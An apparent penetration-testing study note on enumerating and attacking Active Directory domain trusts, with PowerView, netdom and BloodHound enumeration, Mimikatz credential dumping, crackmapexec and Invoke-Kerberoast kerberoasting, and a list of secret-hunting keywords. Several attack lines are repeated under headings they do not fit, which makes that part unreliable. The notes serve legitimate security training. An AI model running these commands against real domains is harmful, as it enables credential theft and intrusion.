---
tags:
  - cpts
  - penetration-testing
  - domain-trusts
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Domain Trusts Primer

> **🎯 Objective:** Understand and enumerate Active Directory domain trusts to identify potential attack vectors.

---

## 📋 Overview

Domain trusts are authentication relationships between Active Directory domains/forests that allow users to access resources across domain boundaries. Understanding these trust relationships is critical for penetration testers as they often provide unintended attack paths, especially in M&A scenarios where security may not have been properly considered during trust establishment.

**Key Concepts:**
- Domain Trusts
- Parent-child trusts
- Cross-link trusts
- External trusts
- Tree-root trusts
- Forest trusts

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance

```powershell
# Import Active Directory module
Import-Module activedirectory

# Enumerate all domain trusts
Get-ADTrust -Filter *
```

### Service-Specific Enumeration

#### Method 1: Built-in AD Module
```powershell
Get-ADTrust -Filter *
```

#### Method 2: PowerView
```powershell
Get-DomainTrustMapping
Get-DomainUser -Domain CHILD.DOMAIN.LOCAL | select SamAccountName
```

#### Method 3: netdom
```cmd
netdom query /domain:inlanefreight.local trust
netdom query /domain:inlanefreight.local dc
netdom query /domain:inlanefreight.local workstation
```

#### Method 4: BloodHound
- **Pre-built query**: "Map Domain Trusts"
- **Visual representation**: Trust relationships and directions

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `*.ldf` / `*.mdb` | Database files containing trust configurations |
| `ntds.dit` / `sam` / `system` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unintended trust relationships | Increased attack surface | High |
| Misconfigured bidirectional trusts | Mutual access between domains | Medium |
| Weak external forest trusts | External domain compromise | High |

### Misconfiguration Checklist
- [ ] Verify all trust relationships are necessary and properly configured.
- [ ] Ensure bidirectional trusts are reviewed for security implications.
- [ ] Check for unintended cross-domain user enumeration.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Cross-Domain Privilege Escalation
```bash
# Example command to escalate privileges using trust relationships
Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords"'
```

### Attack Vector 2: Forest-to-Forest Attacks
```bash
# Exploit external forest trusts for lateral movement
crackmapexec ldap FREIGHTLOGISTICS.LOCAL -u user -p password --kerberoast
```

### Attack Vector 3: Kerberoasting Across Trusts
```bash
# Use kerberoasting to extract service account credentials across trusted domains
Get-DomainUser -Domain CHILD.DOMAIN.LOCAL | Invoke-Kerberoast
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Example command for privilege escalation using trust relationships
Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords"'
```

### Persistence & Lateral Movement
```bash
# Maintain persistence and move laterally across trusted domains
crackmapexec ldap FREIGHTLOGISTICS.LOCAL -u user -p password --kerberoast
```

---

## 🗺️ Exam Mental Model

```text
Domain Trusts -> Parent-child trusts -> Cross-link trusts -> External trusts -> Tree-root trusts -> Forest trusts
    |                                                                                                 |
    v                                                                                                 v
Trust Enumeration (PowerView, netdom) -> Attack Vector Identification (Cross-domain privilege escalation)
```

> [!SUCCESS] Domain Trust Rule of Thumb
> Always verify the purpose and security implications of each trust relationship.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Cross-domain privilege escalation | Monitor for unusual authentication patterns | Review and restrict unnecessary trusts |
| Forest-to-forest attacks | Implement strict access controls between forests | Regularly audit trust configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Domain trusts provide unintended attack paths.
> 2. Enumerate all trust relationships using PowerView and netdom.
> 3. Identify potential privilege escalation routes through cross-domain enumeration.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberos Attacks]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Active Directory Enumeration & Attacks
- [ ] CTF Challenge: Kerberoasting Across Trusts
- [ ] Reproduce exploit manually without tools